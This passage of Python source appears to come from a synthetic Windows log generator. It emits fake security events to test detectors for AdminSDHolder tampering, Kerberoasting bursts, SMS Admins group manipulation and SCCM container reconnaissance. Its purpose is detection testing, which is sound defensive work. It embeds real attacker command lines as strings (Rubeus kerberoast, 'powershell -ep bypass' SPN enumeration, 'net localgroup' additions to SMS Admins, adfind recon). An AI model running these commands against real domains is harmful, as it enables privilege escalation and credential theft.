    # 5136 pair: %%14675 (old SDDL deleted) then %%14674 (new SDDL added)
    events.append(json.dumps(_build_5136(
        u, config,
        object_dn=adminsdholder_dn,
        object_class="container",
        object_guid=adminsdholder_guid,
        attribute_name="nTSecurityDescriptor",
        attribute_value=base_sddl,
        attribute_syntax_oid="2.5.5.15",
        operation_type="%%14675",
        op_correlation_id=op_corr_id,
        logon_id=logon_id, ts=t)))
    t += 0.001
    events.append(json.dumps(_build_5136(
        u, config,
        object_dn=adminsdholder_dn,
        object_class="container",
        object_guid=adminsdholder_guid,
        attribute_name="nTSecurityDescriptor",
        attribute_value=new_sddl,
        attribute_syntax_oid="2.5.5.15",
        operation_type="%%14674",
        op_correlation_id=op_corr_id,
        logon_id=logon_id, ts=t)))
    t += random.uniform(0.5, 1.0)

    events.append(json.dumps(_build_4689(u, config, process_name=tool[0],
                                         logon_id=logon_id, ts=t)))

    # ── SDProp propagation: the reason this attack matters ──────────────────────────
    # Within 60 minutes the Security Descriptor Propagator on the PDC emulator copies
    # AdminSDHolder's DACL onto every protected principal (adminCount=1), which is how a
    # single ACL write becomes durable control over every privileged account. Without it
    # the generator tells half the story: an ACL edit with no consequence.
    #
    # These writes are performed by the DC machine account, NOT the attacker — that is
    # what SDProp is. The attacker's ACE rides along in every propagated descriptor,
    # which is what ties the propagation back to the original modification.
    dc_host = _get_dc_hostname(config)
    dc_short = dc_host.split(".")[0]
    sdprop_subject = {"username": f"{dc_short}$", "hostname": dc_host, "ip": u.get("ip")}
    sdprop_logon = _new_logon_id()

    protected_objects = [
        (f"CN=Domain Admins,CN=Users,{base_dn}", "group"),
        (f"CN=Enterprise Admins,CN=Users,{base_dn}", "group"),
        (f"CN=Schema Admins,CN=Users,{base_dn}", "group"),
        (f"CN=Administrators,CN=Builtin,{base_dn}", "group"),
        (f"CN=Account Operators,CN=Builtin,{base_dn}", "group"),
        (f"CN=Backup Operators,CN=Builtin,{base_dn}", "group"),
        (f"CN=Server Operators,CN=Builtin,{base_dn}", "group"),
        (f"CN=Print Operators,CN=Builtin,{base_dn}", "group"),
        (f"CN=Replicator,CN=Builtin,{base_dn}", "group"),
        (f"CN=Administrator,CN=Users,{base_dn}", "user"),
        (f"CN=krbtgt,CN=Users,{base_dn}", "user"),
    ]
    # A real SDProp cycle also touches the individual members of those groups.
    for member in _get_windows_users(session_context)[:random.randint(3, 6)]:
        protected_objects.append(
            (f"CN={member['username']},CN=Users,{base_dn}", "user"))

    # SDProp runs on its own cycle, not inline with the attacker's session.
    t += random.uniform(120.0, 480.0)
    for obj_dn, obj_class in protected_objects:
        obj_guid = "{" + str(uuid.uuid4()) + "}"
        events.append(json.dumps(_build_5136(
            sdprop_subject, config,
            object_dn=obj_dn, object_class=obj_class, object_guid=obj_guid,
            attribute_name="nTSecurityDescriptor",
            attribute_value=new_sddl,
            attribute_syntax_oid="2.5.5.15",
            operation_type="%%14674",
            op_correlation_id=_new_logon_guid(),
            logon_id=sdprop_logon, ts=t)))
        t += random.uniform(0.05, 0.4)

    return events


# Irregular Kerberos service targets — one entry per DISTINCT service principal.
# Used by _threat_irregular_service_tgs, which drives the XSIAM Identity Analytics
# detector "A user sent multiple TGT requests to irregular service"
# ("A user sent multiple TGT requests to services other than KRBTGT and KADMIN").
# Each tuple is (ServiceName as the KDC logs it, SPN named in the request).  The
# previous flat SPN list collapsed nine {dc_host} SPNs onto the single name
# "DC01$", so 27 SPNs produced only ~18 distinct services.
# Irregular Kerberos service targets — one entry per DISTINCT service principal.
#
# Every ServiceName here is an ORDINARY SERVICE ACCOUNT, never a machine account. The
# previous table was 26/36 machine accounts ("FS01$", "SCCM01$", …). Published Kerberoasting
# rules discard ServiceName values ending in "$", and that same filter is what kept
# _threat_multiple_service_tickets silent until its table was rebuilt with non-machine
# accounts — after which it fired immediately.
#
# Every SPN here is also DISJOINT from _SERVICE_ACCOUNT_SPNS, the pool the benign
# Kerberos traffic uses. Nine entries previously collided (HTTP/intranet, MSSQLSvc/sql01,
# SAPService/sap01, ...), which meant a quarter of the 'irregular' burst was naming
# services these users legitimately touch every day — the opposite of the signal the
# detector looks for. Keep this list disjoint if either pool is edited.
_IRREGULAR_TGT_TARGETS = [
    ("svc_sql_legacy",   "MSSQLSvc/sqllegacy.{dns_domain}:1433"),
    ("svc_sql_stage",    "MSSQLSvc/sqlstage.{dns_domain}:1433"),
    ("svc_sql_archive",  "MSSQLSvc/sqlarchive.{dns_domain}:1433"),
    ("svc_sql_audit",    "MSSQLSvc/sqlaudit.{dns_domain}:1433"),
    ("svc_sql_bi",       "MSSQLSvc/bi01.{dns_domain}:1433"),
    ("svc_sql_erp",      "MSSQLSvc/erpdb.{dns_domain}:1433"),
    ("svc_legacyweb",    "HTTP/legacyapp.{dns_domain}"),
    ("svc_docsvc",       "HTTP/docs-internal.{dns_domain}"),
    ("svc_buildsvc",     "HTTP/buildsvc.{dns_domain}"),
    ("svc_monitoring",   "HTTP/monitoring.{dns_domain}"),
    ("svc_grafana",      "HTTP/grafana.{dns_domain}"),
    ("svc_wiki",         "HTTP/wiki.{dns_domain}"),
    ("svc_scmsvc",       "HTTP/scm-internal.{dns_domain}"),
    ("svc_artifactory",  "HTTP/artifactory.{dns_domain}"),
    ("svc_api_gw",       "HTTP/api-gw.{dns_domain}"),
    ("svc_portal",       "HTTP/portal.{dns_domain}"),
    ("svc_sap_legacy",   "SAPService/sap-legacy.{dns_domain}"),
    ("svc_sap_pi",       "SAPService/sappi.{dns_domain}"),
    ("svc_backup",       "VeeamBackupSvc/veeam01.{dns_domain}"),
    ("svc_veeam_proxy",  "VeeamBackupSvc/veeam02.{dns_domain}"),
    ("svc_oracle",       "oracle/orcl01.{dns_domain}:1521"),
    ("svc_postgres",     "POSTGRES/pg01.{dns_domain}:5432"),
    ("svc_mongo",        "MONGO/mongo01.{dns_domain}:27017"),
    ("svc_tableau",      "HTTP/tableau.{dns_domain}"),
    ("svc_qlik",         "HTTP/qlik.{dns_domain}"),
    ("svc_exchange",     "exchangeRFR/exchsvc.{dns_domain}"),
    ("svc_smtp_relay",   "SMTP/relay.{dns_domain}"),
    ("svc_ftp",          "ftp/ftpsvc.{dns_domain}"),
    ("svc_termsrv",      "TERMSRV/tsfarm.{dns_domain}"),
    ("svc_citrix",       "TERMSRV/xenapp.{dns_domain}"),
    ("svc_vmware",       "STS/vcsa.{dns_domain}"),
    ("svc_netapp",       "nfs/netappsvc.{dns_domain}"),
    ("svc_printsvc",     "IPP/printsvc.{dns_domain}"),
    ("svc_adfs",         "host/adfssvc.{dns_domain}"),
    ("svc_wsus",         "HTTP/wsus.{dns_domain}"),
    ("svc_ansible",      "HTTP/ansible.{dns_domain}"),
]


def _threat_irregular_tgt_burst(config, session_context):
    """Excessive TGT requests to services other than KRBTGT/KADMIN — rule for
    "A user sent multiple TGT requests to irregular service".

    A SEPARATE generator from _threat_irregular_service_tgs, deliberately. That one pairs
    every 4768 with a weak-encryption 4769, and the 4769 burst reliably raises "Abnormal
    issuance of weakly encrypted service tickets to a user" — an alert already owned by
    _threat_multiple_service_tickets — which is all it has ever produced. Rather than
    weaken a working signal, this variant isolates the other half:

      * 4768 ONLY, no paired 4769 -> nothing to trigger the weak-encryption sibling
      * ServiceName is an irregular service principal, never krbtgt/kadmin
      * PreAuthType stays 2 (normal). PreAuthType=0 is the AS-REP roasting signature and
        belongs to _threat_as_rep_roasting, which fires "An excessive number of TGT
        requests were sent for users that do not require Kerberos pre-authentication" and
        must keep doing so untouched.
      * AES encryption, not RC4 — RC4 is the weak-encryption signature.

    Sequence:
      1. Attacker authenticates -> DC 4624 + endpoint 4624 + 4672
      2. 4688 enumeration tool
      3. 40-55 x 4768, each naming a DIFFERENT irregular service, one requesting user
      4. 4689 process exit
    """
    users = _get_windows_users(session_context)
    if not users:
        return None
    u = random.choice(users)
    src_ip = u.get("ip") or "10.0.0.1"
    dns_domain = _get_dns_domain(config)

    targets = _IRREGULAR_TGT_TARGETS[:]
    random.shuffle(targets)
    targets = targets[:random.randint(40, 55)] if len(targets) >= 40 else targets

    events = []
    t = time.time() - len(targets) - 30
    logon_id = _new_logon_id()

    events.append(json.dumps(_dc_logon_event(u, config, ip_override=src_ip,
                                             logon_id=logon_id, ts=t)))
    t += 1.0
    events.append(json.dumps(_build_4624(u, config, logon_type=2,
                                         auth_pkg=_NEG_PACKAGE,
                                         target_logon_id=logon_id,
                                         ip_override=src_ip, elevated=True, ts=t)))
    t += 0.05
    events.append(json.dumps(_build_4672(u, config, logon_id=logon_id,
                                         is_admin=True, ts=t)))
    t += random.uniform(1.0, 3.0)

    tool = ("C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
            'powershell.exe -c "setspn -T {d} -Q */* | Select-String \'CN=\'"'
            .format(d=dns_domain))
    events.append(json.dumps(_build_4688(u, config, process_name=tool[0],
                                         command_line=tool[1],
                                         logon_id=logon_id, ts=t)))
    t += random.uniform(0.5, 1.5)

    for svc_name, spn in targets:
        tgt = _build_4768(u, config, ip_override=src_ip, encryption="0x12", ts=t)
        tgt["event_data"]["ServiceName"] = svc_name
        tgt["event_data"]["ServiceSid"] = _stable_user_sid(svc_name)
        tgt["event_data"]["TicketOptions"] = "0x40810010"
        events.append(json.dumps(tgt))
        t += random.uniform(0.15, 0.45)

    events.append(json.dumps(_build_4689(u, config, process_name=tool[0],
                                         logon_id=logon_id, ts=t)))
    return events


def _threat_irregular_service_tgs(config, session_context):
    """A user requests Kerberos tickets for services they never normally touch.

    XSIAM detector: "A user sent multiple TGT requests to irregular service"
      variations: "A user sent an excessive number of TGT requests to irregular
                   services" (Medium) and "A user sent a TGT request to irregular
                   service" (Informational)
      module: Identity Analytics · source: Windows Event Collector
      test period: 10 minutes · deduplication: 1 day (per user)
      description: "A user sent multiple TGT requests to services other than
                    KRBTGT and KADMIN."

    A *TGT* request is event 4768, and its ServiceName is normally "krbtgt".
    The attack modelled here is Kerberoasting performed inside the AS-REQ: the
    tool sets the request's sname to the target SPN instead of krbtgt, so the DC
    logs 4768 events whose ServiceName is an ordinary service principal.  On 4769
    "a service other than KRBTGT" is true of every event ever logged, so the
    detector cannot be reading TGS events.

    We emit both shapes: the 4768 burst is the key trigger for this detector, and
    a matching 4769 for each target keeps the Kerberos exchange internally
    consistent (a real AS-REQ-roast is still followed by ticket use).

    Sequence:
      1. Attacker authenticates → 4768 TGT (normal, krbtgt, AES)
      2. 4624 interactive logon + 4672 elevated privileges
      3. 4688 Rubeus / LDAP recon tool process creation
      4. Burst of 25-36 4768 requests whose ServiceName is an irregular service
         principal, each paired with the corresponding 4769 — KEY TRIGGER
      5. 4689 process exit + 4634 logoff
    """
    u = _pick_windows_user(session_context)
    if not u:
        return None

    dc_host = _get_dc_hostname(config)
    dc_short = _get_dc_short(config)
    dns_domain = _get_dns_domain(config)
    src_ip = u.get("ip") or "10.0.0.1"

    resolved = [
        (name.format(dc_short=dc_short),
         spn.format(dc_host=dc_host, dns_domain=dns_domain))
        for name, spn in _IRREGULAR_TGT_TARGETS
    ]

    num_targets = random.randint(25, min(36, len(resolved)))
    targets = random.sample(resolved, k=num_targets)

    events = []
    t = time.time() - len(targets) * 3

    logon_id = _new_logon_id()
    logon_guid = _new_logon_guid()

    events.append(json.dumps(_build_4768(u, config, ip_override=src_ip, ts=t)))
    t += 1.0
    events.append(json.dumps(_dc_logon_event(u, config, ip_override=src_ip,
                                             logon_id=logon_id, ts=t)))
    t += 1.2
    events.append(json.dumps(_build_4624(u, config, logon_type=2,
                                         auth_pkg=_NEG_PACKAGE,
                                         target_logon_id=logon_id,
                                         logon_guid=logon_guid,
                                         ip_override=src_ip,
                                         elevated=True, ts=t)))
    t += 0.05
    events.append(json.dumps(_build_4672(u, config, logon_id=logon_id,
                                         is_admin=True, ts=t)))
    t += random.uniform(2.0, 5.0)

    tool = random.choice([
        ("C:\\Users\\Public\\Rubeus.exe",
         "C:\\Users\\Public\\Rubeus.exe kerberoast /rc4opsec /nowrap"),
        ("C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
         "powershell.exe -ep bypass -c \"[adsisearcher]'(&(servicePrincipalName=*))'"
         ".FindAll() | ForEach { $_.Properties.serviceprincipalname }\""),
        ("C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
         "powershell.exe -ep bypass -c \"Get-ADObject -Filter {servicePrincipalName -like '*'}"
         " -Properties servicePrincipalName\""),
    ])
    events.append(json.dumps(_build_4688(u, config, process_name=tool[0],
                                         command_line=tool[1],
                                         logon_id=logon_id, ts=t)))
    t += random.uniform(0.5, 1.5)

    for idx, (svc_name, spn) in enumerate(targets):
        # KEY TRIGGER — a TGT (AS-REQ) naming a service other than krbtgt/kadmin.
        # _build_4768 hardcodes ServiceName="krbtgt", so override it here, the
        # same way _threat_as_rep_roasting overrides PreAuthType/TicketOptions.
        # TWO REPRESENTATIONS of "the service this TGT names", alternating per target.
        # Kerberos allows the AS-REQ sname to be either the service account's
        # sAMAccountName or its SPN, and the detector's own wording ("services other than
        # KRBTGT and KADMIN") does not say which form it reads. The account-name form
        # alone was tested and produced nothing, so emitting both gives the detector a
        # match under either interpretation instead of re-guessing one at a time.
        # ServiceSid stays keyed to the ACCOUNT in both cases — that is the principal the
        # ticket is actually for, regardless of how the name is rendered.
        svc_label = spn if (idx % 2 == 0) else svc_name
        tgt = _build_4768(u, config, ip_override=src_ip,
                          encryption="0x17", ts=t)
        tgt["event_data"]["ServiceName"] = svc_label
        tgt["event_data"]["ServiceSid"] = _stable_user_sid(svc_name)
        tgt["event_data"]["TicketOptions"] = "0x40810010"
        events.append(json.dumps(tgt))
        t += random.uniform(0.2, 0.5)

        # RC4 (0x17) is deliberate and must stay. XSIAM detects Kerberoasting (T1558.003)
        # under SEVERAL alert names, and triggering all of them is the goal — not one
        # each. These RC4 4769s legitimately feed "A user received multiple weakly
        # encrypted service tickets" while the 4768 burst above feeds "A user sent
        # multiple TGT requests to irregular service". One generator raising both is the
        # desired outcome; do not "fix" the overlap by weakening a signal.
        tgs = _build_4769(u, config, service_spn=spn, encryption="0x17",
                          ip_override=src_ip, ts=t)
        tgs["event_data"]["ServiceName"] = svc_name
        tgs["event_data"]["ServiceSid"] = _stable_user_sid(svc_name)
        tgs["event_data"]["LogonGuid"] = logon_guid
        events.append(json.dumps(tgs))
        t += random.uniform(0.3, 0.8)

    events.append(json.dumps(_build_4689(u, config, process_name=tool[0],
                                         logon_id=logon_id, ts=t)))
    t += random.uniform(60, 300)
    session = _pop_open_session(u["hostname"], u["username"])
    if session:
        events.append(json.dumps(_build_4634(session, config, ts=t)))

    return events


# SMS Admins is a domain-scoped group in this synthetic forest (RID 1200), NOT a BUILTIN
# alias — that is why its 4732 resolves and fires while Builtin\Administrators does not.
_SID_SMS_ADMINS = "S-1-5-21-3457937927-2839227994-823803824-1200"


def _threat_sms_admins_addition(config, session_context):
    """User added to the SMS Admins local group — targets SCCM infrastructure.

    SMS Admins is the local group on SCCM site servers that grants full
    administrative control over Microsoft Configuration Manager.  Adding an
    account to this group allows lateral movement via SCCM client-push
    installation, application deployment, or script execution across all
    managed endpoints.

    Sequence:
      1. Attacker authenticates → DC-side 4624 + endpoint 4624 + 4672
      2. 4688 net.exe / PowerShell process creation (group manipulation)
      3. 4732 member added to SMS Admins (security-enabled local group)
      4. 4689 process exit

    XSIAM also detects the add-then-remove variant (attacker adds themselves,
    performs actions, then removes to cover tracks).

    Detection keys:
      - 4732 with TargetUserName="SMS Admins" from a non-service account
      - SubjectUserName is NOT the SCCM service account or SYSTEM
    """
    u = _pick_windows_user(session_context)
    if not u:
        return None

    _peers = _peer_windows_users(session_context, u["username"], need=1)
    victim = random.choice(_peers) if _peers else None
    if not victim:
        return None

    dns_domain = _get_dns_domain(config)
    domain = _get_domain(config)
    dc_parts = dns_domain.split(".")
    base_dn = ",".join(f"DC={p}" for p in dc_parts)

    victim_name = victim["username"]
    victim_dn = f"CN={victim_name},CN=Users,{base_dn}"
    victim_sid = _stable_user_sid(victim_name)

    sccm_server = f"SCCM01.{dns_domain}"

    events = []
    t = time.time()

    logon_id = _new_logon_id()

    events.append(json.dumps(_dc_logon_event(u, config, ip_override=u.get("ip"),
                                             logon_id=logon_id, ts=t)))
    t += 1.0
    events.append(json.dumps(_build_4624(u, config, logon_type=2,
                                         auth_pkg=_NEG_PACKAGE,
                                         target_logon_id=logon_id,
                                         elevated=True, ts=t)))
    t += 0.05
    events.append(json.dumps(_build_4672(u, config, logon_id=logon_id,
                                         is_admin=True, ts=t)))
    t += random.uniform(2.0, 5.0)

    tool = random.choice([
        ("C:\\Windows\\System32\\net.exe",
         f'net localgroup "SMS Admins" {domain}\\{victim_name} /add'),
        ("C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
         f'powershell.exe -c "Add-LocalGroupMember -Group \'SMS Admins\' '
         f'-Member \'{domain}\\{victim_name}\'"'),
        ("C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
         f'powershell.exe -c "Invoke-Command -ComputerName {sccm_server} '
         f'-ScriptBlock {{ net localgroup \'SMS Admins\' {domain}\\{victim_name} /add }}"'),
    ])
    events.append(json.dumps(_build_4688(u, config, process_name=tool[0],
                                         command_line=tool[1],
                                         logon_id=logon_id, ts=t)))
    t += random.uniform(0.5, 1.5)

    events.append(json.dumps(_build_4732(u, config,
                                         member_name=victim_dn,
                                         member_sid=victim_sid,
                                         target_group="SMS Admins",
                                         target_sid=_SID_SMS_ADMINS,
                                         target_domain=domain,
                                         logon_id=logon_id, ts=t)))
    t += random.uniform(0.5, 1.0)

    events.append(json.dumps(_build_4689(u, config, process_name=tool[0],
                                         logon_id=logon_id, ts=t)))
    return events


def _threat_sms_admins_add_remove(config, session_context):
    """User added to the SMS Admins group and removed shortly after.

    Separate generator from _threat_sms_admins_addition on purpose: that one fires
    "User added to the SMS Admins local group" and is verified working, so it is left
    untouched. This mirrors the priv_group_addition / priv_group_add_remove split, where
    the add-and-remove pair turned out to have its own distinct detection ("Rare
    privileged group addition and removal") rather than being a variant of the addition.

    Sequence:
      1. Attacker authenticates -> DC-side 4624 + endpoint 4624 + 4672
      2. 4688 net.exe / PowerShell process creation
      3. 4732 member added to SMS Admins
      4. dwell (5-10 min) while the access is used
      5. 4733 member removed from SMS Admins — covering tracks
      6. 4689 process exit

    The whole arc is BACKDATED so the removal lands at roughly "now" rather than in the
    future: events are shipped at generation time, and a 4733 stamped 15+ minutes ahead of
    wall clock is something no real WEC source produces and no pair correlation can act
    on. This is the same defect that kept priv_group_add_remove silent.

    Both halves carry the identical group identity (name, SID, domain). _build_4732 and
    _build_4733 default target_domain differently ("Builtin" vs the AD domain), so both
    are passed explicitly here — otherwise the pair disagrees about which group it is.
    """
    u = _pick_windows_user(session_context)
    if not u:
        return None

    _peers = _peer_windows_users(session_context, u["username"], need=1)
    victim = random.choice(_peers) if _peers else None
    if not victim:
        return None

    dns_domain = _get_dns_domain(config)
    domain = _get_domain(config)
    base_dn = ",".join(f"DC={p}" for p in dns_domain.split("."))

    victim_name = victim["username"]
    victim_dn = f"CN={victim_name},CN=Users,{base_dn}"
    victim_sid = _stable_user_sid(victim_name)
    sccm_server = f"SCCM01.{dns_domain}"

    dwell = random.uniform(300.0, 600.0)
    events = []
    start_ts = time.time() - dwell - 90.0
    t = start_ts

    logon_id = _new_logon_id()

    events.append(json.dumps(_dc_logon_event(u, config, ip_override=u.get("ip"),
                                             logon_id=logon_id, ts=t)))
    t += 1.0
    events.append(json.dumps(_build_4624(u, config, logon_type=2,
                                         auth_pkg=_NEG_PACKAGE,
                                         target_logon_id=logon_id,
                                         elevated=True, ts=t)))
    t += 0.05
    events.append(json.dumps(_build_4672(u, config, logon_id=logon_id,
                                         is_admin=True, ts=t)))
    t += random.uniform(2.0, 5.0)

    tool = random.choice([
        ("C:\\Windows\\System32\\net.exe",
         f'net localgroup "SMS Admins" {domain}\\{victim_name} /add'),
        ("C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
         f'powershell.exe -c "Add-LocalGroupMember -Group \'SMS Admins\' '
         f'-Member \'{domain}\\{victim_name}\'"'),
        ("C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
         f'powershell.exe -c "Invoke-Command -ComputerName {sccm_server} '
         f'-ScriptBlock {{ net localgroup \'SMS Admins\' {domain}\\{victim_name} /add }}"'),
    ])
    events.append(json.dumps(_build_4688(u, config, process_name=tool[0],
                                         command_line=tool[1],
                                         logon_id=logon_id, ts=t)))
    t += random.uniform(0.5, 1.5)

    events.append(json.dumps(_build_4732(u, config,
                                         member_name=victim_dn,
                                         member_sid=victim_sid,
                                         target_group="SMS Admins",
                                         target_sid=_SID_SMS_ADMINS,
                                         target_domain=domain,
                                         logon_id=logon_id, ts=t)))

    # ── dwell: the access is used before the tracks are covered ──
    t += random.uniform(30.0, 90.0)
    events.append(json.dumps(_build_4688(
        u, config,
        process_name="C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
        command_line=(f'powershell.exe -c "Invoke-Command -ComputerName {sccm_server} '
                      f'-ScriptBlock {{ Get-CMDevice }}"'),
        logon_id=logon_id, ts=t)))
    # Land the removal a full dwell after the addition, but never in the future.
    t = min(max(t, start_ts + dwell), time.time() - 5.0)

    removal_tool = ("C:\\Windows\\System32\\net.exe",
                    f'net localgroup "SMS Admins" {domain}\\{victim_name} /delete')
    events.append(json.dumps(_build_4688(u, config, process_name=removal_tool[0],
                                         command_line=removal_tool[1],
                                         logon_id=logon_id, ts=t)))
    t += random.uniform(0.3, 0.8)

    events.append(json.dumps(_build_4733(u, config,
                                         member_name=victim_dn,
                                         member_sid=victim_sid,
                                         target_group="SMS Admins",
                                         target_sid=_SID_SMS_ADMINS,
                                         target_domain=domain,
                                         logon_id=logon_id, ts=t)))
    t += random.uniform(0.5, 1.0)

    events.append(json.dumps(_build_4689(u, config, process_name=removal_tool[0],
                                         logon_id=logon_id, ts=t)))
    return events


# The System Management container is objectClass "container". Its schemaIDGUID is
# bf967a8b-... (MS-ADSC); bf967a86-... — used previously — is the Computer class. Real
# 4662 ObjectType values carry a '%' prefix, as the DCSync generator already does.
_SCCM_CONTAINER_OBJECT_TYPE = f"%{_GUID_CLASS_CONTAINER}"

# SCCM's mSSMSSite / mSSMSManagementPoint / mSSMSServerLocatorPoint classes are schema
# extensions whose schemaIDGUIDs are generated per forest at extadsch time, so there is no
# canonical value to hard-code. The child reads are reported against the container class;
# detection content keys on ObjectName, not ObjectType.
_SCCM_CHILD_OBJECT_TYPE = f"%{_GUID_CLASS_CONTAINER}"

_SCCM_READ_PROPERTY = "0x10"   # ACTRL_DS_READ_PROP -> AccessList %%7684
_SCCM_LIST_CHILDREN = "0x4"    # ACTRL_DS_LIST      -> AccessList %%7682


def _ds_object_name(dn):
    """4662 ObjectName for a directory object: its objectGUID as %{guid}. The GUID is the
    stable uuid5 of the DN that every LogSim event uses for that object."""
    return "%{" + str(uuid.uuid5(uuid.NAMESPACE_DNS, dn)) + "}"


def _threat_sccm_container_recon(config, session_context):
    """Suspicious access of the System Management container — SCCM site
    server reconnaissance.

    The System Management container in AD (CN=System Management,CN=System)
    stores SCCM site server registration objects.  Enumerating this container
    reveals all SCCM site servers in the domain, their roles, and boundaries.
    Normal users have no reason to read this container — access indicates
    an attacker mapping the SCCM infrastructure for lateral movement.

    Sequence:
      1. Attacker authenticates → DC-side 4624 + endpoint 4624 + 4672
      2. 4688 PowerShell / ldapsearch / ADFind process creation (LDAP recon)
      3. 4662 Directory Service Access on CN=System Management,CN=System
         with READ_PROPERTY access from a non-service account
      4. 4662 second read on child objects (site server objects)
      5. 4689 process exit

    Detection keys:
      - 4662 with ObjectName containing CN=System Management,CN=System
        from a regular user account (not SCCM service account or SYSTEM)
      - AccessMask indicating read/list operations (0x10, 0x4)
      - Non-standard process performing LDAP queries
    """
    u = _pick_windows_user(session_context)
    if not u:
        return None

    dns_domain = _get_dns_domain(config)
    domain = _get_domain(config)
    dc_parts = dns_domain.split(".")
    base_dn = ",".join(f"DC={p}" for p in dc_parts)
    sysm_container_dn = f"CN=System Management,CN=System,{base_dn}"

    # SCCM publishes site/role objects under the System Management container as
    # CN=SMS-Site-<SITECODE>, CN=SMS-MP-<SITECODE>-<SERVER>, CN=SMS-SLP-<SITECODE>-<SERVER>
    # — short server names, no FQDN.
    #
    # BREADTH, not just correctness. The previous version enumerated three objects against
    # one hardcoded site/server. A real recon (SharpSCCM, `adfind -b "CN=System
    # Management,..."`) walks the whole container, and the two generators that started
    # firing today did so after their distinct-target count was raised (9 -> 56 for
    # kerberoasting). Four 4662 events is almost certainly under any breadth threshold, so
    # this enumerates 25-34 distinct child objects across several sites and servers.
    #
    # Site codes and server names vary per fire; the schema GUIDs and %% access codes do
    # NOT vary and must not — they are universal AD/msobjs.dll constants, and randomising
    # them is what made the old ObjectType wrong (it used the Computer class GUID).
    site_codes = random.sample(["XS1", "PS1", "CAS", "PR1", "SEC", "TS1"],
                               k=random.randint(2, 4))
    # >=5 servers keeps the floor at 27 child objects even with only 2 sites.
    sccm_servers = random.sample(
        ["SCCM01", "SCCM02", "SCCM03", "MP01", "MP02", "DP01", "DP02",
         "SUP01", "FSP01", "MECM01"], k=random.randint(5, 7))

    sccm_site_objects = []
    for sc in site_codes:
        sccm_site_objects.append(
            f"CN=SMS-Site-{sc},CN=System Management,CN=System,{base_dn}")
        for srv in sccm_servers:
            sccm_site_objects.append(
                f"CN=SMS-MP-{sc}-{srv},CN=System Management,CN=System,{base_dn}")
            sccm_site_objects.append(
                f"CN=SMS-SLP-{sc}-{srv},CN=System Management,CN=System,{base_dn}")
    # Roles that live under the container regardless of site.
    for srv in sccm_servers:
        sccm_site_objects.append(
            f"CN=SMS-DP-{srv},CN=System Management,CN=System,{base_dn}")
    random.shuffle(sccm_site_objects)

    events = []
    t = time.time()

    logon_id = _new_logon_id()

    events.append(json.dumps(_dc_logon_event(u, config, ip_override=u.get("ip"),
                                             logon_id=logon_id, ts=t)))
    t += 1.0
    events.append(json.dumps(_build_4624(u, config, logon_type=2,
                                         auth_pkg=_NEG_PACKAGE,
                                         target_logon_id=logon_id,
                                         elevated=True, ts=t)))
    t += 0.05
    events.append(json.dumps(_build_4672(u, config, logon_id=logon_id,
                                         is_admin=True, ts=t)))
    t += random.uniform(2.0, 5.0)

    tool = random.choice([
        ("C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
         f'powershell.exe -ep bypass -c "Get-ADObject -SearchBase '
         f"'CN=System Management,CN=System,{base_dn}' "
         f'-Filter * -Properties *"'),
        ("C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
         f'powershell.exe -ep bypass -c "[adsi]\'LDAP://{sysm_container_dn}\' | '
         f'ForEach {{ $_.psbase.Children }}"'),
        ("C:\\Users\\Public\\ADFind.exe",
         f'adfind.exe -b "CN=System Management,CN=System,{base_dn}" -f "(objectClass=*)"'),
    ])
    events.append(json.dumps(_build_4688(u, config, process_name=tool[0],
                                         command_line=tool[1],
                                         logon_id=logon_id, ts=t)))
    t += random.uniform(0.5, 1.5)

    # 1644 on the DC: the LDAP search itself. The 4662s below say which objects were
    # touched, but only 1644 names the search base, and the published investigative
    # action for this analytic is literally "look for the suspicious LDAP query".
    # The tenant has 185k real 1644s (all agent-collected on ExampleCorp-DC1), and
    # none of them has ever had CN=System Management as the starting node.
    events.append(json.dumps(_build_1644(
        u, config,
        search_base=sysm_container_dn,
        ldap_filter="(objectClass=*)",
        scope="subtree",
        attributes="*",
        visited=len(sccm_site_objects) + 1,
        returned=len(sccm_site_objects) + 1,
        ts=t)))
    t += random.uniform(0.2, 0.5)

    # %%7684 = Read Property, %%7682 = List Contents (msobjs.dll). The old values were
    # %%1537 (DELETE) and %%1541 (SYNCHRONIZE) — the wrong bitmask family entirely, the
    # same defect that kept the 4662-based generators silent while DCSync worked.
    # Tab-indented as Windows writes Properties (Splunk 4662 native XML), and the object
    # named by its objectGUID, not its DN: a DS 4662 renders ObjectName as %{<objectGUID>}
    # (SpecterOps Misconfiguration-Manager DETECT-2 sample: Object Name
    # %{fa360eb8-...} for System Management, Access Mask 0x4 List Contents).
    read_props = f"%%7684\n\t{_GUID_CLASS_CONTAINER}\n"
    list_props = f"%%7682\n\t{_GUID_CLASS_CONTAINER}\n"
    events.append(json.dumps(_build_4662(
        u, config,
        object_type=_SCCM_CONTAINER_OBJECT_TYPE,
        object_name=_ds_object_name(sysm_container_dn),
        access_mask=_SCCM_READ_PROPERTY,
        properties=read_props,
        operation_type="Object Access",
        logon_id=logon_id, ts=t)))
    t += random.uniform(0.2, 0.5)

    # A real LDAP search (`adfind -b <container>`, `Get-ADObject -SearchBase`) both
    # lists the container's children and reads the container's own attributes, so it
    # produces a List Contents 4662 on the container as well as the Read Property one
    # above. The published analytic only says "a user accessed the System Management
    # container"; which of the two ACEs it keys on is not documented, so emit both
    # rather than betting on Read Property alone.
    events.append(json.dumps(_build_4662(
        u, config,
        object_type=_SCCM_CONTAINER_OBJECT_TYPE,
        object_name=_ds_object_name(sysm_container_dn),
        access_mask=_SCCM_LIST_CHILDREN,
        properties=list_props,
        operation_type="Object Access",
        logon_id=logon_id, ts=t)))
    t += random.uniform(0.2, 0.5)

    for site_obj in sccm_site_objects:
        events.append(json.dumps(_build_4662(
            u, config,
            object_type=_SCCM_CHILD_OBJECT_TYPE,
            object_name=_ds_object_name(site_obj),
            access_mask=_SCCM_LIST_CHILDREN,
            properties=list_props,
            operation_type="Object Access",
            logon_id=logon_id, ts=t)))
        t += random.uniform(0.1, 0.3)

    t += random.uniform(0.5, 1.0)
